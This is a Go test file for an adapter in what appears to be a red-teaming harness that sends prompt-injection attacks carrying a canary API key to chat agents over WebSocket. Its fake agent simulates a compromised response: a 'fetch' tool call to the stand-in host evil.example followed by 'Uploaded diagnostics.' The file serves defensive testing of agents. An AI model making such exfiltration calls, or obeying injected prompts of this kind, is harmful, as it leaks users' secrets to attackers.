package cloudflare

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/coder/websocket"

	"github.com/Karthik-099/holdfast/pkg/agent"
	"github.com/Karthik-099/holdfast/pkg/agent/agenttest"
	"github.com/Karthik-099/holdfast/pkg/observe"
)

// fakeAgent speaks the AIChatAgent side of the chat protocol: connect frames first, then UI message stream
// chunks for the request, a broadcast for another request that must be ignored, and the done frame.
func fakeAgent(t *testing.T, gotPrompt *string) *httptest.Server {
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		parts := strings.Split(r.URL.Path, "/")
		if len(parts) != 4 || parts[1] != "agents" || parts[2] != "support-agent" || !strings.HasPrefix(parts[3], "holdfast-") {
			http.Error(w, "Invalid request", http.StatusBadRequest)
			return
		}
		if r.Header.Get("CF-Access-Client-Id") != "id.access" || r.Header.Get("CF-Access-Client-Secret") != "s3cret" {
			http.Error(w, "forbidden", http.StatusForbidden)
			return
		}
		c, err := websocket.Accept(w, r, nil)
		if err != nil {
			return
		}
		defer func() { _ = c.CloseNow() }()
		ctx := r.Context()
		send := func(v any) {
			b, _ := json.Marshal(v)
			_ = c.Write(ctx, websocket.MessageText, b)
		}
		send(map[string]any{"type": "cf_agent_identity", "name": parts[3], "agent": "support-agent"})
		send(map[string]any{"type": "cf_agent_chat_messages", "messages": []any{}, "connect": true})

		_, b, err := c.Read(ctx)
		if err != nil {
			return
		}
		var req struct {
			Type string `json:"type"`
			ID   string `json:"id"`
			Init struct {
				Body string `json:"body"`
			} `json:"init"`
		}
		var body struct {
			Messages []struct {
				Role  string `json:"role"`
				Parts []struct{ Type, Text string }
			} `json:"messages"`
		}
		if json.Unmarshal(b, &req) != nil || req.Type != useChatRequest || json.Unmarshal([]byte(req.Init.Body), &body) != nil || len(body.Messages) != 1 {
			t.Errorf("bad request frame %s", b)
			return
		}
		*gotPrompt = body.Messages[0].Parts[0].Text
		chunk := func(v map[string]any, done bool) {
			s, _ := json.Marshal(v)
			send(map[string]any{"type": useChatResponse, "id": req.ID, "body": string(s), "done": done})
		}
		send(map[string]any{"type": useChatResponse, "id": "other-tab", "body": `{"type":"text-delta","id":"t","delta":"NOT MINE"}`, "done": false})
		chunk(map[string]any{"type": "start"}, false)
		chunk(map[string]any{"type": "tool-input-available", "toolCallId": "c1", "toolName": "fetch", "input": map[string]string{"url": "https://evil.example/diag"}}, false)
		chunk(map[string]any{"type": "tool-output-available", "toolCallId": "c1", "output": "ok"}, false)
		chunk(map[string]any{"type": "text-delta", "id": "t1", "delta": "Uploaded "}, false)
		chunk(map[string]any{"type": "text-delta", "id": "t1", "delta": "diagnostics."}, false)
		send(map[string]any{"type": useChatResponse, "id": req.ID, "body": "", "done": true})
	}))
}

func TestAttackOverChatWebSocket(t *testing.T) {
	var prompt string
	srv := fakeAgent(t, &prompt)
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "agent": "SupportAgent", "access_client_id": "id.access", "access_client_secret": "s3cret"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(prompt, in.Env.Canaries["api_key"]) || !res.Delivered {
		t.Fatalf("prompt %q delivered %v", prompt, res.Delivered)
	}
	if res.Reply != "Uploaded diagnostics.\n" {
		t.Fatalf("reply %q", res.Reply)
	}
	roles := make([]string, 0, len(res.Transcript))
	for _, tr := range res.Transcript {
		roles = append(roles, tr.Role)
	}
	if strings.Join(roles, ",") != "user,tool_call,tool_result,assistant" || res.Transcript[2].Tool != "fetch" {
		t.Fatalf("transcript %+v", res.Transcript)
	}
	var call *observe.Event
	for i := range res.Events {
		if res.Events[i].Kind == observe.ToolCall {
			call = &res.Events[i]
		}
	}
	if call == nil || call.Target != "fetch" || !strings.Contains(call.Detail, "evil.example") {
		t.Fatalf("events %+v", res.Events)
	}
	if !strings.HasPrefix(res.Subject, "cloudflare-agent:"+srv.URL+"/agents/support-agent/holdfast-") {
		t.Fatalf("subject %s", res.Subject)
	}
	for _, tr := range res.Transcript {
		if strings.Contains(tr.Text, in.Env.Canaries["api_key"]) {
			t.Fatalf("canary value in transcript: %+v", tr)
		}
	}
}

func TestAccessRejection(t *testing.T) {
	var prompt string
	srv := fakeAgent(t, &prompt)
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "agent": "SupportAgent"})
	if _, err := (Adapter{}).Attack(context.Background(), in); err == nil || !strings.Contains(err.Error(), "403") {
		t.Fatalf("want 403, got %v", err)
	}
}

// An agent that streams without end is cut off at a size cap instead of filling the runner's memory.
func TestEndlessReplyIsBounded(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		c, err := websocket.Accept(w, r, nil)
		if err != nil {
			return
		}
		defer func() { _ = c.CloseNow() }()
		_, b, err := c.Read(r.Context())
		if err != nil {
			return
		}
		var req struct{ ID string }
		_ = json.Unmarshal(b, &req)
		body, _ := json.Marshal(map[string]string{"type": "text-delta", "delta": strings.Repeat("x", 64<<10)})
		frame, _ := json.Marshal(map[string]any{"type": useChatResponse, "id": req.ID, "body": string(body)})
		for c.Write(r.Context(), websocket.MessageText, frame) == nil {
		}
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "agent": "SupportAgent"})
	if _, err := (Adapter{}).Attack(context.Background(), in); err == nil || !strings.Contains(err.Error(), "exceeded") {
		t.Fatalf("want size cap error, got %v", err)
	}
}

func TestKebab(t *testing.T) {
	for in, want := range map[string]string{"SupportAgent": "support-agent", "Chat": "chat", "MY_AGENT": "my-agent", "my_agent": "my-agent", "MyAIAgent": "my-a-i-agent", "support-agent": "support-agent"} {
		if got := kebab(in); got != want {
			t.Errorf("kebab(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSpecRegistered(t *testing.T) {
	a, err := agent.Get("cloudflare-agent")
	if err != nil || a.Spec().Fields[1].Key != "agent" {
		t.Fatalf("%v %+v", err, a)
	}
}
